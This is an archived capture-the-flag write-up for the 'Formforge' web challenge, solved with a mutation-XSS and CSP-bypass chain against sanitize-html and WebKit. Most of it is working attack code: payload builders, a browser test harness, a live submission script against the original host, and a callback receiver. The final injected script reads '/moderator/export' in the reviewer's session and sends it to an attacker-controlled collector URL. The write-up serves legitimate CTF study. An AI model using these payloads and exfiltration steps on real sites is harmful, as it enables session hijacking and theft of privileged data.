# Writeup — Formforge (Web, 400 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Web / Formforge — 400 pts, 227 solves · [`../description.md`](../description.md)
- **Handout:** [`../files/`](../files) (1 file)
- **Local instance:** `http://localhost:3000` (hostname alias `formforge.test:3000`) — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Web/Formforge/recreate/server" && docker compose up --build`
- **Note:** the scripts below still point at the original host (`136.71.x.x`); swap in `127.0.0.1` + the local port above to run them against the recreation.

---

## Description

FormForge renders user HTML forms for a moderator under a strict CSP. The target is the moderator's internal export.

## Solution

The sanitizer allowed raw `style` content. `</style/>` closes that element in WebKit even though the sanitizer preserved it as if it were still inside the style block. The preview then moved the sanitized markup through a template and `innerHTML`. A `g` wrapper hid an SVG script from the direct-child removal, and `selectedcontent` caused WebKit to clone and execute it.

CSP restricted scripts to the same origin. The app’s `/static/js/telemetry.js?page=...` route escaped quotes but not the preceding backslash, letting a crafted `page` value become JavaScript. The script fetched `/moderator/export` in the reviewer’s session and navigated to a temporary collector with the result. The SVG attribute needed for delivery was `href`, not `src`. One report visit yielded the accepted flag.

This is the payload builder used for the reported form. Replace the collector argument with an HTTPS endpoint you own if reproducing the challenge in a local copy.

**Process**

1. Reproduce the supplied `sanitize-html` configuration locally. It allows `style` content. The string `</style/>` survives sanitization but WebKit closes the style element there, so later SVG markup becomes active HTML.
2. Trace the preview's second parse: sanitized markup enters a JSON script, then `preview.js` serializes a template into `innerHTML`. A `g` wrapper keeps the SVG script from the preview's direct-child `svg > script` removal. WebKit's `selectedcontent` handling then runs the cloned script.
3. A direct external script is blocked by CSP. Use the same-origin telemetry endpoint as the script source. Its `page` parameter escapes quotes but not the preceding backslash, so the returned JavaScript contains attacker-controlled statements. The SVG external-script attribute must be `href`; `src` did not execute.
4. Verify the full sanitizer-to-WebKit chain with a harmless marker and the challenge's CSP. The final script fetches `/moderator/export` with the reviewer's cookie and navigates to a controlled HTTPS collector with the response. One reviewer callback supplied the accepted flag.

Reproduces the sanitizer behavior and builds the first browser payload locally.

```javascript
const sanitize = require('sanitize-html');

const opts = {
  allowedTags: ['b','i','em','strong','a','p','br','h1','h2','h3','label','input','form','ul','ol','li','style'],
  allowedAttributes: {},
  allowVulnerableTags: true,
};

function buildPayload(script) {
  // The telemetry route escapes quotes without escaping existing backslashes.
  const page = 'x\\";' + script + '//';
  const src = '/static/js/telemetry.js?page=' + encodeURIComponent(page);
  // The style element survives the sanitizer; </style/> closes it in WebKit.
  return '<style></style/><select><selectedcontent></selectedcontent>' +
    '<option><svg><g><script href="' + src + '"></script></g></svg></option></select>';
}

const payload = buildPayload('globalThis.__ffProbe=1;');
const cleaned = sanitize(payload, opts);
if (!cleaned.includes('<selectedcontent>') || !cleaned.includes('<script href=')) {
  throw new Error('Sanitizer did not preserve the intended markup');
}
console.log(JSON.stringify({ payload, cleaned }));
```

Builds the final sanitized payload with the configured callback destination.

```javascript
const sanitize = require('sanitize-html');

const collector = process.argv[2];
if (!collector || !/^https:\/\/[a-z0-9.-]+\/collect$/.test(collector)) {
  throw new Error('Pass the verified owned HTTPS /collect URL');
}
const code = "fetch('/moderator/export').then(r=>r.ok?r.text():null).then(t=>{if(t)location.href='" + collector + "?data='+encodeURIComponent(t)})";
const page = 'x\\";' + code + '//';
const src = '/static/js/telemetry.js?page=' + encodeURIComponent(page);
const markup = '<style></style/><select><selectedcontent></selectedcontent><option><svg><g><script href="' + src + '"></script></g></svg></option></select>';
const opts = { allowedTags: ['b','i','em','strong','a','p','br','h1','h2','h3','label','input','form','ul','ol','li','style'], allowedAttributes: {}, allowVulnerableTags: true };
if (!sanitize(markup, opts).includes('<script href=')) throw new Error('payload did not survive sanitization');
process.stdout.write(markup + '\n');
```

Tests the sanitized payload in WebKit and Chromium under the challenge's rendering conditions.

```javascript
const { webkit, chromium } = require('playwright');
const sanitize = require('sanitize-html');
const fs = require('fs');

const opts = { allowedTags: ['b','i','em','strong','a','p','br','h1','h2','h3','label','input','form','ul','ol','li','style'], allowedAttributes: {}, allowVulnerableTags: true };
const preview = fs.readFileSync('preview_actual.js', 'utf8');
const csp = "default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; base-uri 'none'; frame-src 'none'; child-src 'none'";
const injected = process.env.TEST_EXFIL ? "fetch('/moderator/export').then(r=>r.text()).then(t=>location.href='https://collector.test/?d='+encodeURIComponent(t));" : 'globalThis.__ffProbe=1;';
const pageParam = 'x\\";' + injected + '//';
const src = '/static/js/telemetry.js?page=' + encodeURIComponent(pageParam);
const script = process.env.TEST_INLINE ? '<script>globalThis.__ffProbe=1</script>' : '<script href="' + src + '"></script>';
const tail = '<option><svg><g>' + script + '</g></svg></option></select>';
const variants = [
  '<style></style/><select><selectedcontent></selectedcontent>' + tail,
  '<style></style/><select><button><selectedcontent></selectedcontent></button>' + tail,
  '<style></style/><select><button><selectedcontent></selectedcontent></button>' + tail + '</style>',
];

(async () => {
  const browser = await (process.env.TEST_CHROMIUM ? chromium : webkit).launch({ headless: true, executablePath: process.env.WEBKIT_BIN });
  for (const [i, markup] of variants.entries()) {
    const cleaned = sanitize(markup, opts);
    const context = await browser.newContext();
    const page = await context.newPage();
    const events = [];
    page.on('console', x => events.push('console:' + x.text()));
    page.on('pageerror', x => events.push('error:' + x.message));
    page.on('request', x => events.push('request:' + x.url()));
    await page.route('**/*', async route => {
      const url = new URL(route.request().url());
      if (url.pathname === '/forms/test') {
        const data = JSON.stringify(cleaned).replace(/</g, '\\u003c');
        const html = '<!doctype html><html><body><div id="preview"></div><script type="application/json" id="form-data">' + data + '</script><script src="/static/js/preview.js"></script></body></html>';
        return route.fulfill({ status: 200, contentType: 'text/html', headers: process.env.TEST_NO_CSP ? {} : {'content-security-policy': csp}, body: html });
      }
      if (url.pathname === '/static/js/preview.js') return route.fulfill({ status: 200, contentType: 'application/javascript', body: preview });
      if (url.pathname === '/moderator/export') return route.fulfill({ status: 200, contentType: 'text/plain', body: 'flag{local_dummy}' });
      if (url.pathname === '/static/js/telemetry.js') {
        const p = url.searchParams.get('page').replace(/"/g, '\\"');
        return route.fulfill({ status: 200, contentType: 'application/javascript', body: 'var __page="' + p + '";' });
      }
      return route.fulfill({ status: 404, body: 'not found' });
    });
    await page.goto('http://formforge.test/forms/test');
    await page.waitForTimeout(1000);
    const result = await page.evaluate(() => ({ probe: globalThis.__ffProbe || 0, html: document.getElementById('preview')?.innerHTML || '', url: location.href }));
    console.log(JSON.stringify({ i, cleaned, result, events }));
    await context.close();
  }
  await browser.close();
})().catch(e => { console.error(e); process.exit(1); });
```

Submits a controlled live probe and records whether the reviewer executes it.

```javascript
const fs = require('fs');
const crypto = require('crypto');
const sanitize = require('sanitize-html');

const origin = 'http://136.71.2.216:6011';
const collector = process.env.FORMFORGE_COLLECTOR;
if (!collector || !/^https:\/\/[a-z0-9.-]+\/collect$/.test(collector)) throw new Error('set FORMFORGE_COLLECTOR to the verified owned HTTPS /collect URL');
const receiptFile = '../../operator_collector/received.secret';
const marker = 'ff-probe-' + crypto.randomBytes(8).toString('hex');
const code = 'location.href=\'' + collector + '?data=' + marker + '\';';
const param = 'x\\";' + code + '//';
const src = '/static/js/telemetry.js?page=' + encodeURIComponent(param);
const markup = '<style></style/><select><selectedcontent></selectedcontent><option><svg><g><script href="' + src + '"></script></g></svg></option></select>';
const opts = { allowedTags: ['b','i','em','strong','a','p','br','h1','h2','h3','label','input','form','ul','ol','li','style'], allowedAttributes: {}, allowVulnerableTags: true };
if (!sanitize(markup, opts).includes('<script href=')) throw new Error('payload did not survive sanitization');

(async () => {
  const created = await fetch(origin + '/api/forms', { method: 'POST', headers: {'content-type': 'application/json'}, body: JSON.stringify({markup}) });
  if (!created.ok) throw new Error('create failed: ' + created.status);
  const {id} = await created.json();
  console.log('Created harmless probe form', id, 'marker', marker);
  const reported = await fetch(origin + '/forms/' + id + '/report', { method: 'POST' });
  if (!reported.ok) throw new Error('report failed: ' + reported.status);
  console.log('Reported form; waiting for marker receipt');
  for (let i = 0; i < 30; i++) {
    await new Promise(r => setTimeout(r, 1000));
    if (fs.existsSync(receiptFile) && fs.readFileSync(receiptFile, 'utf8').includes(marker)) {
      console.log('MARKER_RECEIVED');
      return;
    }
  }
  console.log('Marker not received in 30 seconds');
})().catch(e => { console.error(e.message); process.exit(1); });
```

Receives the browser callback and stores the returned challenge data privately.

```python
#!/usr/bin/env python3
"""Minimal private callback receiver for the authorized FormForge CTF bot."""

import os
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit


ROOT = Path(__file__).resolve().parent
DEST = ROOT / "received.secret"


class Handler(BaseHTTPRequestHandler):
    def log_message(self, *_args):
        pass

    def do_GET(self):
        parsed = urlsplit(self.path)
        if parsed.path == "/ping":
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ready\n")
            return
        if parsed.path != "/collect":
            self.send_error(404)
            return
        value = parse_qs(parsed.query, keep_blank_values=True).get("data", [])
        if len(value) != 1 or len(value[0]) > 2048:
            self.send_error(400)
            return
        payload = value[0].encode("utf-8", "strict")
        flags = os.O_WRONLY | os.O_APPEND | os.O_CREAT
        if hasattr(os, "O_NOFOLLOW"):
            flags |= os.O_NOFOLLOW
        fd = os.open(DEST, flags, 0o600)
        try:
            os.fchmod(fd, 0o600)
            os.write(fd, payload + b"\n")
            os.fsync(fd)
        finally:
            os.close(fd)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok\n")


if __name__ == "__main__":
    HTTPServer(("127.0.0.1", 8765), Handler).serve_forever()
```

**Flag:** `flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}`
